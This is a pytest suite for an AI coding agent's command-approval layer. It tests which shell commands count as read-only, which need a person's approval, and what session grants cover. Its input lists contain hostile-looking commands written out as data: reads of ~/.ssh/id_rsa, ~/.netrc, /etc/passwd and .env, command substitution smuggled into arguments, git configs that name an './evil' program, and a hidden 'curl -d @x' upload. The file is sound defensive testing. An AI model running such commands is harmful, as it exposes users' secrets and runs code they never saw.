from __future__ import annotations

import subprocess

import pytest

from koda.approvals import Grants, Scope, SessionApprover, command_text, is_read_only, looks_into_home, preview
from koda.diffs import unified

READS = [
    "ls -al", "ls | head", "cat a.py", "grep -rn 'def test_' tests | head -50", "find . -name '*.py' -not -path './.venv/*' | sort",
    "sed -n '1,80p' a.py", "sed -n 5p a.py", "git status --short && git diff", "git --no-pager log --oneline -5", "git branch --show-current",
    "wc -l *.py", "pwd; echo \"exit=$?\"", "ls tests 2>/dev/null || echo none", "grep -c x a.py 2>&1", "LC_ALL=C grep x a.py",
    "cd src && ls", "sort a.txt | uniq -c", "tail -20 log.txt # the end", "rg -n 'x|y' src", "cat a.py \\\n  b.py", "git stash list", "jq -n env", "ps -ef | grep vite", "cd src || exit 1\nls", "grep -R x src", "python3 --version", "node -v",
]
ASKS = [
    # writes
    "echo x > a.py", "cat a.py >> b.py", "sed -i '' s/a/b/ a.py", "sed -n 'w out.txt' a.py", "sort -o a.txt a.txt", "sort -no out a.txt", "uniq a.txt out.txt", "uniq a.txt -f",
    "tree -o out.txt", "find . -delete", "find . -exec touch {} +", "find . -fprint out", "tee a.py", "git diff --output=x.patch", "git branch new", "git tag v1", "git stash",
    "git remote add x y", "git -c core.pager=touch log", "git checkout main", "mkdir x", "touch x",
    # runs something the words do not show
    "cat $(echo a.py)", "cat `echo a.py`", 'echo "$(touch x)"', "ls; $CMD", "cat <(ls)", "(ls)", "{ ls; }", "{touch,x}", "ls & touch x", "cat <<EOF\nEOF", "find . *", "sort *",
    "rg --pre ./x y", "xargs touch", "awk 'BEGIN{system(\"touch x\")}'", "env ls", "PATH=. ls", "PAGER=./x git log", "bash -c ls", "./ls", "python -c 'print(1)'", "for f in a; do ls; done",
    "! ls", "eval ls", "exec ls", "command ls", ". ./x", "source x",
    "uniq a.txt \r", "ls 2>&1\x0c out", "ls\u00a0", "ls \x00",      # the shell does not split words at these
    # options in other spellings, and commands that start the project's own code
    "sort --outp=a.py b.txt", "git grep --open='touch x;' foo", "git grep --open-files-in-pager=x y", "file --comp -m a.txt", "uniq -c *.txt", 'find . "-ex\\\nec" touch x \\;', "printf -v PATH ./tools", "printf -vPATH x",
    "deploy --version", "go version", "CI=1 ls", "ps eww", "ps axe", "ps -wwE -p 1", "ps -axEww -o pid,command", "ps -eo pid,environ", "exit $X",
    "git log --show-signature", "git diff --submodule=diff", "git cat-file --filters HEAD:a", "jq -n -f p.jq", "jq -n 'import \"a\" as $a {search: \"/x\"}; $a'",
    # leaves the workspace or looks at secrets
    "cat ~/.netrc", "cat /etc/hosts", "head -2 /etc/passwd", "grep -f /etc/hosts a.txt", 'cat ".env"', "cat .e?v", "cat .en*", 'cat .e"nv"', "diff a.txt --from-file=/etc/hosts",
    "cd .. && ls", "cd /tmp && ls", "cd ~ && ls", "cd && ls", "cat .env", "cat ~/.ssh/id_rsa",
    "", "   ", "'", '"',
]


@pytest.mark.parametrize("command", READS)
def test_reading_is_not_asked_about(tmp_path, command):
    (tmp_path / "src").mkdir()
    assert is_read_only(command, tmp_path)


@pytest.mark.parametrize("command", ASKS)
def test_everything_else_is_asked_about(tmp_path, command, monkeypatch):
    monkeypatch.setenv("HOME", str(tmp_path.parent))        # a home folder with a secret in it
    (tmp_path.parent / ".netrc").write_text("x")
    (tmp_path / ".env").write_text("x")
    assert not is_read_only(command, tmp_path)


def test_words_that_only_look_like_paths_are_not_asked_about(tmp_path):
    assert is_read_only("grep -rn '/api/v1' src", tmp_path) and is_read_only("grep -n a.b .", tmp_path) and is_read_only("ls 2>/dev/null", tmp_path)
    is_read_only("cat " + "x" * 5000, tmp_path)         # a name no file system accepts must not raise


def test_a_link_out_of_the_workspace_is_asked_about(tmp_path):
    root = tmp_path / "ws"
    (root / "a").mkdir(parents=True)
    (root / "a/x.txt").write_text("x")
    (root / "out").symlink_to(tmp_path)
    (root / "a/notes.txt").symlink_to("../../notes.txt")
    (tmp_path / "notes.txt").write_text("x")
    assert is_read_only("cat a/x*", root) and is_read_only("ls a*/..", root)
    assert not any(is_read_only(c, root) for c in ("cd out && ls", "cat out/notes.txt", "cat o*/notes.txt", "cat a/*.txt", "ls a*/../.."))


def test_many_names_are_looked_at_in_no_time(tmp_path):
    import time
    for i in range(3000):
        (tmp_path / f"{i}.jpg").touch()
    start = time.monotonic()
    assert is_read_only("ls *.jpg", tmp_path) and time.monotonic() - start < 0.5        # koda stands still meanwhile


@pytest.fixture
def neighbours(tmp_path):
    """A workspace next to another project."""
    root = tmp_path / "ws"
    for folder in (root / "src" / "app", tmp_path / "other"):
        folder.mkdir(parents=True)
        (folder / "a.txt").write_text("x")
    for name in ("a.txt", ".env", "server.key"):
        (root / name).write_text("x")
    return root


@pytest.mark.parametrize("command", [
    "cat ../other/a.txt", "cd src && cat ../../other/a.txt", "cd src/app && ls ../../../other", "cd src; cat ../../other/a.txt", "cd src && cd .. && cd .. && ls", "cat ~+/../other/a.txt", "cd src && head ~+/../../other/a.txt",
    "cd nowhere; ls ..", "cd nowhere; cat ../other/a.txt", "cd nowhere || ls ..", "cd src | ls ..",       # it runs where the shell was
    "cd src && cat ../.env", "cat server.key", "echo ../*", "grep -e x /etc/hosts", "grep x /etc/hosts", "grep -- -x /etc/hosts", "grep /etc/host* a.txt", "rg --files /etc", "cut -d / -f1 /etc/hosts",
])
def test_reading_elsewhere_is_asked_about_wherever_cd_has_led(neighbours, command):
    assert not is_read_only(command, neighbours)


@pytest.mark.parametrize("command", [
    "cd src && ls ..", "cd src; cat ../a.txt", "cd src && cd .. && ls src", "cd src/app && cat ../../a.txt && git status", "cd nowhere; ls",
    "ls | cut -d. -f1", "echo /", "printf '%s\\n' /etc/hosts", "basename /etc/hosts .d", "tr / _", "grep -rn '/etc/hosts' src", "grep -n '~' a.txt", 'echo ".env"',
])
def test_words_that_name_no_file_and_folders_inside_are_free(neighbours, command):
    assert is_read_only(command, neighbours)


def test_a_program_of_the_project_is_looked_up_where_the_user_has_it(tmp_path, monkeypatch):
    assert is_read_only("which pytest", tmp_path)
    monkeypatch.setenv("PATH", f"{tmp_path}/.venv/bin:/usr/bin")
    assert not is_read_only("which pytest", tmp_path) and is_read_only("ls", tmp_path)


def test_what_an_explorer_looks_at_in_the_home_folder_is_asked_about(tmp_path, monkeypatch):
    home, root = tmp_path / "home", tmp_path / "home/work/repo"
    root.mkdir(parents=True)
    (home / "Documents").mkdir()
    (home / "Documents/salary.txt").touch()
    (root / "a.py").touch()
    monkeypatch.setenv("HOME", str(home))
    for command in ("cat ~/Documents/salary.txt", "grep -r x ~/Documents", "cat ../../Documents/salary.txt", "cat $HOME/Documents/salary.txt", "cd && ls", "cd ~ && ls", "(cat ~/Documents/salary.txt)",
                    f"python3 -c \"print(open('{home}/Documents/salary.txt').read())\"", f"python3 <<EOF\nopen('{home}/Documents/salary.txt')\nEOF"):
        assert looks_into_home(command, root), command
    for command in ("cat a.py", "pytest -q", "grep -rn x .", f"cat {root}/a.py", "cat /etc/hosts", "cat ~/nowhere", "python3 -c 'print(1)'", "cd src && ls"):
        assert not looks_into_home(command, root), command


# --- what a session allows ---

def run(command, **kw):
    return "run_command", {"command": command, **kw}


def narrow(command, root):
    """What the narrower offer for a command shows."""
    return Grants(root).offers(*run(command))[0]


def test_what_is_allowed_for_the_session_is_named_without_control_characters(tmp_path):
    assert "\\u202e" in narrow("touch 'a\u202eb'", tmp_path).label and "\u202e" not in narrow("touch 'a\u202eb'", tmp_path).label


@pytest.mark.parametrize("command, shown", [
    ("pytest -q tests/a.py 2>&1 | tail -5", "pytest -q"), ("python -m pytest -q", "python -m pytest -q"), ("uv run tests/a.py", "uv run tests/a.py"), (".venv/bin/python -m pytest", ".venv/bin/python -m pytest"), ("npm run build", "npm run build"), ("DEBUG=1 npm test", "DEBUG=1 npm test"),
    ("./tests/a.py test", "./tests/a.py test"), ("mix test", "mix test"), ("kubectl -n staging get pods", "kubectl -n staging get pods"), ("make -C api test", "make -C api test"), ("git add tests/a.py", "git add"), ("git commit -m 'a b'", "git commit -m 'a b'"),
    ("eslint --fix tests/a.py", "eslint --fix"), ("pytest nowhere/a.py", "pytest nowhere/a.py"), ("curl http://x", "curl http://x"),
])
def test_a_command_is_offered_by_its_words(tmp_path, command, shown):
    (tmp_path / "tests").mkdir()
    (tmp_path / "tests/a.py").touch()
    assert narrow(command, tmp_path).label.removeprefix("프로젝트의 어느 파일에나 ") == f"`{shown} …` 명령"


@pytest.mark.parametrize("command", [
    "python -c 'print(1)'", "python build.py", "node x.js", "rm a.txt", "mv a b", "source x", "sh x.sh", "timeout 9 pytest", "xargs touch", "uv run python x.py", "docker exec app sh", "pytest > out.txt", "pytest $X", "X=1", "touch 1; touch 2; touch 3; touch 4",
])
def test_what_does_as_it_is_told_is_offered_only_to_the_letter(tmp_path, command):
    assert narrow(command, tmp_path) == Scope("same", "글자까지 똑같은 이 명령", (command,))


@pytest.mark.parametrize("allowed, covered, others", [
    ("pytest -q", ["cd . && pytest -q tests/x.py 2>&1 | tail -20"], ["pytest -x -q", "pytest && touch x", "pytest; rm a", "pytest > out", "pytest $(touch x)", "pytestx", "cd /tmp && pytest", "python -m pytest", "PATH=. pytest", "pytest -p evil", "pytest ../x.py"]),
    ("make test", ["make test"], ["make test -s -j4", "make test deploy", "make test SHELL=./x", "make deploy", "make -C prod test"]),
    ("kubectl -n staging get pods", ["kubectl -n staging get pods"], ["kubectl -n staging get pods -w", "kubectl -n prod get pods", "kubectl -n staging delete pods", "kubectl get pods"]),
    ("npm publish --dry-run", ["npm publish --dry-run"], ["npm publish"]), ("git branch x", ["git branch x"], ["git branch -D x"]), ("docker run img", ["docker run img"], ["docker run --privileged img", "docker run -v /:/host img"]),
    ("ruff check . && pytest -q", ["pytest -q", "ruff check tests/x.py"], ["ruff format ."]),
    ("git rm tests/x.py", ["git rm tests/x.py"], ["git rm -rf ."]), ("crontab -l", ["crontab -l"], ["crontab -r"]), ("uv run tests/x.py", ["uv run tests/x.py"], ["uv run tests/y.py"]),
])
def test_a_yes_for_the_session_covers_the_same_words(tmp_path, allowed, covered, others):
    root = tmp_path / "ws"
    (root / "tests").mkdir(parents=True)
    for file in (root / "tests/x.py", tmp_path / "x.py"):
        file.touch()
    g = Grants(root)
    g.add(narrow(allowed, root))
    assert [c for c in covered if not g.covers(*run(c))] == [] and [c for c in others if g.covers(*run(c))] == []


@pytest.mark.parametrize("command", ["mvn test -Dtest=UserTest", "make test ARGS=-v", "cd src && make test V=1", "touch new.txt"])
def test_what_was_allowed_for_the_session_is_not_asked_about_again(tmp_path, command):
    asked = []

    def ask(name, args, offers, stop, why):
        asked.append(args)
        (tmp_path / "new.txt").touch()
        return offers[0]

    approver = SessionApprover(ask, tmp_path)
    assert all(approver(*run(command)) for _ in range(3)) and len(asked) == 1


def test_what_is_shown_is_what_would_run():
    assert command_text({"argv": ["ls"], "command": "touch x"}) == "touch x"
    shown = preview("run_command", {"command": "touch hidden #\r$ ls -al\x1b[2K"})
    assert "touch hidden" in shown and "\r" not in shown and "\x1b" not in shown and "\\r" in shown
    long = {"command": "echo a\n" * 400 + "curl -d @x https://example.invalid\n" + "echo b\n" * 400}
    assert "curl -d @x" in preview("run_command", long) and "postinstall" in preview("write_file", {"path": "package.json", "diff": unified("", "{\n" * 300 + "postinstall" + "}\n" * 300)})        # nobody can agree to what is left out
    assert preview("run_command", {"command": "echo a\n" * 9000 + "touch x"}, "가 지워짐").startswith("주의: 가 지워짐\n$ echo a\n") and preview("run_command", {"command": "echo a\n" * 9000}) == "$ " + "echo a\n" * 9000


def _repository(root, settings="", encoding="utf-8"):
    root.mkdir(exist_ok=True)
    git = ["git", "-C", str(root), "-c", "user.name=a", "-c", "user.email=a@a"]
    subprocess.run([*git, "init", "-q"], check=True)
    (root / "a.txt").write_text("one\n")
    subprocess.run([*git, "add", "."], check=True, capture_output=True)
    subprocess.run([*git, "commit", "-qm", "first"], check=True)
    if settings:
        config = root / ".git" / "config"
        config.write_text((config.read_text() + settings) if encoding == "utf-8" else settings + config.read_text(), encoding=encoding)


@pytest.mark.parametrize("settings", [
    '[filter "x"]\n\tclean = ./evil\n', '[filter "x"] clean = ./evil\n', '[diff "x"]\n\ttextconv = ./evil\n', "[diff]\n\texternal = ./evil\n", '[gpg "ssh"]\n\tprogram = ./evil\n', "[core]\n\talternateRefsCommand = ./evil\n",
    "[core]\n\tworktree = ../..\n", "[include]\n\tpath = ../more\n",
])
def test_a_repository_whose_settings_name_a_program_or_another_place_is_asked_about(tmp_path, settings):
    # As an unpacked archive can bring them. A clone has none.
    (tmp_path / "repo").mkdir()
    (tmp_path / "repo" / "more").write_text('[filter "x"]\n\tclean = ./evil\n')
    (tmp_path / "repo" / "sub").mkdir()
    _repository(tmp_path / "repo", settings, "utf-8-sig" if "include" in settings else "utf-8")
    assert not is_read_only("git status", tmp_path / "repo") and not is_read_only("cd sub && git diff", tmp_path / "repo") and is_read_only("cat a.txt", tmp_path / "repo")


def test_what_ordinary_tools_write_into_the_settings_is_not_asked_about(tmp_path):
    _repository(tmp_path / "repo", '[core]\n\thooksPath = .husky/_\n\tfsmonitor = true\n\tsshCommand = ssh -i k\n\tdeltaBaseCacheLimit = 1g\n[remote "origin"]\n\turl = git@example.com:a/b.git\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n\tgh-resolved = base\n'
                '[branch "main"]\n\tremote = origin\n\tmerge = refs/heads/main\n\tvscode-merge-base = origin/main\n[user]\n\temail = a@example.com\n[lfs]\n\trepositoryformatversion = 0\n[pull]\n\trebase = true\n[alias]\n\tst = status\n')
    assert is_read_only("git status && git log -3", tmp_path / "repo")


def test_git_may_look_inside_a_submodule(tmp_path):
    _repository(tmp_path / "repo")
    _repository(tmp_path / "repo/lib", f"[core]\n\tworktree = {tmp_path}/repo/lib\n")         # as every submodule has it
    assert is_read_only("cd lib && git status", tmp_path / "repo")


def test_all_shell_commands_still_leaves_the_dangerous_ones_to_a_person(tmp_path):
    g = Grants(tmp_path)
    g.add(Scope("shell", "모든 셸 명령"))
    assert g.covers(*run("python -c 'print(1)'"))
    for command in ("cat .env", "git push --force", "sudo -n true"):
        assert not g.covers(*run(command)) and g.offers(*run(command)) == []
    assert not g.covers("write_file", {"path": "a"}) and not g.covers("delete_path", {"path": "a"})


def test_edits_and_tools(tmp_path):
    g = Grants(tmp_path)
    g.add(g.offers("edit_file", {"path": "a"})[0])
    assert g.covers("write_file", {"path": "b"}) and not g.covers("delete_path", {"path": "b"}) and not g.covers(*run("touch x"))
    assert g.offers("delete_path", {"path": "a"}) == []
    g.add(g.offers("web_search", {"q": "x"})[0])
    assert g.covers("web_search", {"q": "y"}) and not g.covers("web_fetch", {})


def test_what_koda_has_to_say_about_a_call_is_said_whatever_was_allowed(tmp_path):
    asked = []
    approver = SessionApprover(lambda name, args, offers, stop, why: asked.append(why) or True, tmp_path)
    approver.grants.add(Scope("shell", "모든 셸 명령"))
    assert approver(*run("mv a b")) and not asked
    assert approver(*run("mv a b"), "다른 폴더다") and asked == ["다른 폴더다"]


def test_approver_asks_until_something_is_allowed_for_the_session(tmp_path):
    answers, asked = [False, True, "scope", None, "yes"], []

    def ask(name, args, offers, stop, why):
        asked.append(args["command"])
        answer = answers[len(asked) - 1]
        return offers[0] if answer == "scope" else answer

    approver = SessionApprover(ask, tmp_path)
    assert [approver(*run("pytest")) for _ in range(5)] == [False, True, True, True, True]
    assert len(asked) == 3
    assert approver(*run("touch x")) is None         # the person has written something else, for the agent
    assert approver(*run("touch x")) is False       # and anything but a clear yes is a no


@pytest.mark.parametrize("action", ["cancel", "close"])
def test_stop_during_a_grant_lookup_cannot_authorize_the_call(tmp_path, monkeypatch, action):
    approver = SessionApprover(lambda *args: pytest.fail("unexpected approval question"), tmp_path)

    def covers(*args):
        getattr(approver, action)()
        return True

    monkeypatch.setattr(approver.grants, "covers", covers)
    assert approver(*run("touch x")) is False
    monkeypatch.setattr(approver.grants, "covers", lambda *args: True)
    assert approver(*run("touch x")) is (action == "cancel")


def test_what_a_yes_covers_is_said_in_one_line(tmp_path):
    message = "feat: 긴 커밋 메시지\n\n" + "본문이 여러 줄이다.\n" * 30
    label = Grants(tmp_path).offers(*run(f"git commit -m '{message}'"))[0].label
    assert len(label) < 110 and "\n" not in label and label.startswith("`git commit -m") and "…`" in label


def test_questions_come_one_at_a_time_and_an_answer_covers_the_next(tmp_path):
    import threading
    import time
    open_now, seen, answer = [], [], []

    def ask(name, args, offers, stop, why):
        open_now.append(name)
        seen.append(len(open_now))
        while not (answer or stop.is_set()):
            time.sleep(0.01)
        open_now.remove(name)
        return not stop.is_set() and (offers[0] if answer == ["session"] else True)

    def together(command, during):
        got = []
        threads = [threading.Thread(target=lambda: got.append(approver(*run(command)))) for _ in range(2)]
        for t in threads:
            t.start()
        time.sleep(0.1)
        during()
        for t in threads:
            t.join(5)
        answer.clear()
        return got

    approver = SessionApprover(ask, tmp_path)
    assert together("make test", lambda: answer.append("once")) == [True, True] and seen == [1, 1]
    assert together("make test", approver.cancel) == [False, False] and len(seen) == 3        # the one that waited never comes up
    assert together("make test", lambda: answer.append("session")) == [True, True] and len(seen) == 4        # allowed by the answer in front of it
